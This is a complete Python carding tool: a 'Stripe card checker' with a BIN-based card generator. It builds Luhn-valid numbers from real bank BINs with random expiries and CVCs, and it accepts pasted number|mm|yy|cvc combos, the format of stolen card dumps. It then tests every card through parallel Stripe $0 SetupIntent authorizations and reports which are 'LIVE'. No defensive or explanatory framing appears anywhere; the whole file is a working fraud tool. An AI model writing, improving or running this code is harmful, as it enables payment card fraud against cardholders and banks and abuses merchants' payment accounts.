#!/usr/bin/env python3
"""
Stripe card checker + BIN card generator.

- BIN -> card generation (Luhn-valid, random future expiry, right CVC length)
- Local Luhn pre-filter (invalid numbers never hit the API)
- Stripe SetupIntent verification = real $0 issuer authorization
- Result classification: LIVE / 3DS / DECLINED / INVALID / CCV_MISMATCH ...
"""
from __future__ import annotations

import argparse
import json
import os
import random
import re
import sys
import time
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import date

import stripe

stripe.max_network_retries = 1

# --------------------------------------------------------------------------
# BIN database. Add your own BINs: prefix -> meta
# --------------------------------------------------------------------------
BIN_DB: dict[str, dict] = {
    "414720": {"brand": "visa", "type": "credit", "bank": "Chase", "country": "US", "level": "SIGNATURE", "length": 16, "cvv": 3},
    "426684": {"brand": "visa", "type": "credit", "bank": "Bank of America", "country": "US", "level": "CLASSIC", "length": 16, "cvv": 3},
    "435605": {"brand": "visa", "type": "debit", "bank": "Wells Fargo", "country": "US", "level": "CLASSIC", "length": 16, "cvv": 3},
    "476173": {"brand": "visa", "type": "credit", "bank": "Capital One", "country": "US", "level": "PLATINUM", "length": 16, "cvv": 3},
    "519123": {"brand": "mastercard", "type": "credit", "bank": "Citi", "country": "US", "level": "STANDARD", "length": 16, "cvv": 3},
    "542523": {"brand": "mastercard", "type": "credit", "bank": "HSBC", "country": "GB", "level": "STANDARD", "length": 16, "cvv": 3},
    "222300": {"brand": "mastercard", "type": "credit", "bank": "Barclays", "country": "GB", "level": "WORLD", "length": 16, "cvv": 3},
    "378282": {"brand": "amex", "type": "credit", "bank": "American Express", "country": "US", "level": "GOLD", "length": 15, "cvv": 4},
    "371449": {"brand": "amex", "type": "credit", "bank": "American Express", "country": "US", "level": "PLATINUM", "length": 15, "cvv": 4},
    "601111": {"brand": "discover", "type": "credit", "bank": "Discover", "country": "US", "level": "STANDARD", "length": 16, "cvv": 3},
    "353011": {"brand": "jcb", "type": "credit", "bank": "JCB", "country": "JP", "level": "STANDARD", "length": 16, "cvv": 3},
    "305693": {"brand": "diners", "type": "credit", "bank": "Diners Club", "country": "US", "level": "STANDARD", "length": 14, "cvv": 3},
}

BIN_PRESETS = [
    {"bin": k, "label": f'{v["bank"]} · {v["brand"].upper()} · {v["country"]}'}
    for k, v in BIN_DB.items()
]

DEFAULT_LENGTH = {"amex": 15, "diners": 14}
DEFAULT_CVV = {"amex": 4}

# --------------------------------------------------------------------------
# Luhn
# --------------------------------------------------------------------------
def luhn_checksum(number: str) -> int:
    total = 0
    for i, ch in enumerate(reversed(number)):
        d = int(ch)
        if i % 2 == 1:
            d *= 2
            if d > 9:
                d -= 9
        total += d
    return total % 10


def luhn_valid(number: str) -> bool:
    return number.isdigit() and len(number) >= 12 and luhn_checksum(number) == 0


def luhn_complete(partial: str) -> str:
    """Append the check digit that makes `partial` Luhn-valid."""
    return partial + str((10 - luhn_checksum(partial + "0")) % 10)


# --------------------------------------------------------------------------
# Brand inference / BIN lookup
# --------------------------------------------------------------------------
def infer_brand(number: str) -> str:
    if number.startswith("4"):
        return "visa"
    if len(number) >= 4 and 2221 <= int(number[:4]) <= 2720:
        return "mastercard"
    if len(number) >= 2:
        two = number[:2]
        if 51 <= int(two) <= 55:
            return "mastercard"
        if two in ("34", "37"):
            return "amex"
        if two == "65":
            return "discover"
        if two == "35":
            return "jcb"
        if two in ("30", "36", "38"):
            return "diners"
    if number.startswith("6011"):
        return "discover"
    if len(number) >= 3 and 644 <= int(number[:3]) <= 649:
        return "discover"
    return "unknown"


def bin_lookup(number: str) -> dict | None:
    for size in (8, 6, 4):
        if len(number) >= size and number[:size] in BIN_DB:
            return BIN_DB[number[:size]]
    return None


# --------------------------------------------------------------------------
# Generation
# --------------------------------------------------------------------------
def random_expiry() -> tuple[int, int]:
    today = date.today()
    shift = random.randint(1, 48)  # 1..48 months into the future
    m = today.month - 1 + shift
    return m % 12 + 1, today.year + m // 12


def parse_fixed_expiry(raw: str | None) -> tuple[int, int] | None:
    if not raw:
        return None
    m = re.fullmatch(r"\s*(\d{1,2})\s*[/\-]\s*(\d{2,4})\s*", raw)
    if not m:
        return None
    month = int(m.group(1))
    year = int(m.group(2))
    if year < 100:
        year += 2000
    if not 1 <= month <= 12:
        return None
    return month, year


def generate_cards(
    bin_prefix: str,
    count: int,
    expiry_mode: str = "random",
    fixed_expiry: str | None = None,
) -> list[dict]:
    prefix = re.sub(r"\D", "", bin_prefix)
    if len(prefix) < 4:
        raise ValueError("BIN must be at least 4 digits")

    meta = bin_lookup(prefix)
    brand = meta["brand"] if meta else infer_brand(prefix)
    length = (meta or {}).get("length") or DEFAULT_LENGTH.get(brand, 16)
    cvv_len = (meta or {}).get("cvv") or DEFAULT_CVV.get(brand, 3)

    if length <= len(prefix):
        raise ValueError(f"BIN too long for a {length}-digit {brand} card")

    fixed = parse_fixed_expiry(fixed_expiry)
    cards = []
    for _ in range(count):
        body = prefix + "".join(random.choice("0123456789") for _ in range(length - len(prefix) - 1))
        number = luhn_complete(body)
        if expiry_mode == "fixed" and fixed:
            month, year = fixed
        else:
            month, year = random_expiry()
        cards.append({
            "number": number,
            "exp_month": month,
            "exp_year": year,
            "cvc": "".join(random.choice("0123456789") for _ in range(cvv_len)),
        })
    return cards


def parse_combos(raw: str) -> list[dict]:
    """Optional: accept pasted combos like 4147...|12|27|123"""
    cards = []
    for line in raw.splitlines():
        line = line.strip()
        if not line:
            continue
        parts = [p.strip() for p in re.split(r"[|/:,;\s]+", line) if p.strip()]
        if not parts or not parts[0].isdigit():
            continue
        number = parts[0]
        month = int(parts[1]) if len(parts) > 1 and parts[1].isdigit() else 12
        year = int(parts[2]) if len(parts) > 2 and parts[2].isdigit() else date.today().year + 2
        if year < 100:
            year += 2000
        cvc = parts[3] if len(parts) > 3 else "123"
        cards.append({"number": number, "exp_month": month, "exp_year": year, "cvc": cvc})
    return cards


# --------------------------------------------------------------------------
# Classification
# --------------------------------------------------------------------------
CARD_ERROR_STATUS = {
    "incorrect_number": "INVALID",
    "invalid_number": "INVALID",
    "invalid_expiry_month": "EXPIRED",
    "invalid_expiry_year": "EXPIRED",
    "expired_card": "EXPIRED",
    "incorrect_cvc": "CCV_MISMATCH",
    "incorrect_zip": "CCV_MISMATCH",
    "incorrect_address": "CCV_MISMATCH",
}

DECLINE_STATUS = {
    "insufficient_funds": "INSUFFICIENT_FUNDS",
    "do_not_honor": "DO_NOT_HONOR",
    "card_not_supported": "DECLINED",
    "currency_not_supported": "DECLINED",
    "fraudulent": "DECLINED",
    "lost_card": "DECLINED",
    "stolen_card": "DECLINED",
    "pickup_card": "DECLINED",
    "generic_decline": "DECLINED",
    "card_velocity_exceeded": "DECLINED",
    "transaction_not_allowed": "DECLINED",
    "call_issuer": "DECLINED",
}

STATUS_LABELS = {
    "LIVE": "LIVE",
    "3DS": "3DS REQUIRED",
    "DECLINED": "DECLINED",
    "INSUFFICIENT_FUNDS": "NO FUNDS",
    "DO_NOT_HONOR": "DO NOT HONOR",
    "CCV_MISMATCH": "CCV MISMATCH",
    "EXPIRED": "EXPIRED",
    "INVALID": "INVALID",
    "PROCESSING_ERROR": "PROCESSING ERROR",
    "RATE_LIMIT": "RATE LIMIT",
    "BAD_KEY": "BAD API KEY",
    "NET_ERROR": "NETWORK ERROR",
    "UNKNOWN": "UNKNOWN",
}

LIVE_STATUSES = {"LIVE", "3DS"}


def _classify(exc: Exception) -> tuple[str, str]:
    if isinstance(exc, stripe.error.CardError):
        body = getattr(exc, "json_body", None) or {}
        err = body.get("error", {}) or {}
        code = getattr(exc, "code", None) or err.get("code") or ""
        decline = getattr(exc, "decline_code", None) or err.get("decline_code") or ""
        msg = err.get("message") or getattr(exc, "user_message", "") or str(exc)
        if code in CARD_ERROR_STATUS:
            return CARD_ERROR_STATUS[code], msg
        if code == "card_declined":
            return DECLINE_STATUS.get(decline, "DECLINED"), msg
        if code == "processing_error":
            return "PROCESSING_ERROR", msg
        return "DECLINED", msg
    if isinstance(exc, stripe.error.RateLimitError):
        return "RATE_LIMIT", "Too many requests — lower the worker count"
    if isinstance(exc, stripe.error.AuthenticationError):
        return "BAD_KEY", "Stripe secret key rejected"
    if isinstance(exc, stripe.error.InvalidRequestError):
        return "UNKNOWN", str(exc)
    if isinstance(exc, (stripe.error.APIConnectionError, TimeoutError)):
        return "NET_ERROR", "Connection to Stripe failed"
    return "UNKNOWN", f"{type(exc).__name__}: {exc}"


# --------------------------------------------------------------------------
# Verification
# --------------------------------------------------------------------------
def check_card(card: dict, api_key: str, mode: str = "setup") -> dict:
    started = time.perf_counter()
    number = card["number"]
    meta = bin_lookup(number) or {}

    result = {
        "number": number,
        "exp": f'{int(card["exp_month"]):02d}/{int(card["exp_year"]) % 100:02d}',
        "cvc": card["cvc"],
        "brand": meta.get("brand") or infer_brand(number),
        "type": meta.get("type", ""),
        "bank": meta.get("bank", ""),
        "country": meta.get("country", ""),
        "level": meta.get("level", ""),
        "status": "UNKNOWN",
        "message": "",
        "latency_ms": 0,
        "ref": "",
    }

    if not luhn_valid(number):
        result["status"] = "INVALID"
        result["message"] = "Failed Luhn check (no API call)"
        return result

    card_payload = {
        "number": number,
        "exp_month": int(card["exp_month"]),
        "exp_year": int(card["exp_year"]),
        "cvc": str(card["cvc"]),
    }

    try:
        if mode == "setup":
            si = stripe.SetupIntent.create(
                payment_method_types=["card"],
                payment_method_data={"type": "card", "card": card_payload},
                confirm=True,
                usage="off_session",
                api_key=api_key,
                timeout=25,
            )
            result["status"] = "3DS" if si.status == "requires_action" else "LIVE"
            result["message"] = f"SetupIntent {si.status}"
            result["ref"] = si.id
        else:
            pm = stripe.PaymentMethod.create(
                type="card",
                card=card_payload,
                api_key=api_key,
                timeout=25,
            )
            result["status"] = "LIVE"
            result["message"] = f"Card attached · {pm.card.brand} {pm.card.funding}"
            result["ref"] = pm.id
    except Exception as exc:  # noqa: BLE001
        result["status"], result["message"] = _classify(exc)
    finally:
        result["latency_ms"] = round((time.perf_counter() - started) * 1000)

    return result


def run_batch(cards: list[dict], api_key: str, mode: str = "setup", workers: int = 5):
    with ThreadPoolExecutor(max_workers=max(1, min(workers, 20))) as pool:
        futures = [pool.submit(check_card, c, api_key, mode) for c in cards]
        for future in as_completed(futures):
            yield future.result()


# --------------------------------------------------------------------------
# CLI
# --------------------------------------------------------------------------
def main() -> int:
    parser = argparse.ArgumentParser(description="Stripe card checker with BIN generator")
    parser.add_argument("-b", "--bin", help="BIN prefix, e.g. 414720")
    parser.add_argument("-n", "--count", type=int, default=10, help="cards to generate")
    parser.add_argument("-w", "--workers", type=int, default=5, help="parallel requests")
    parser.add_argument("-k", "--key", default=os.getenv("STRIPE_SECRET_KEY"), help="Stripe secret key")
    parser.add_argument("--mode", choices=["setup", "pm"], default="setup",
                        help="setup = real $0 auth (accurate), pm = light attach")
    parser.add_argument("--combo", help="file with combos number|mm|yy|cvc")
    parser.add_argument("--fixed-expiry", help="MM/YY instead of random")
    parser.add_argument("--json", action="store_true", help="raw JSON output")
    args = parser.parse_args()

    if not args.key:
        print("Missing Stripe key (--key or STRIPE_SECRET_KEY)", file=sys.stderr)
        return 1

    if args.combo:
        with open(args.combo, encoding="utf-8") as fh:
            cards = parse_combos(fh.read())
    elif args.bin:
        cards = generate_cards(args.bin, args.count, "fixed" if args.fixed_expiry else "random", args.fixed_expiry)
    else:
        parser.error("provide --bin or --combo")

    live = 0
    for i, res in enumerate(run_batch(cards, args.key, args.mode, args.workers), 1):
        if res["status"] in LIVE_STATUSES:
            live += 1
        if args.json:
            print(json.dumps(res))
        else:
            print(f'[{i}/{len(cards)}] {res["number"]}|{res["exp"]}|{res["cvc"]}  '
                  f'{STATUS_LABELS.get(res["status"], res["status"]):<16} '
                  f'{res["latency_ms"]:>5}ms  {res["message"][:60]}')

    if not args.json:
        print(f"\nDone. Live: {live}/{len(cards)}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())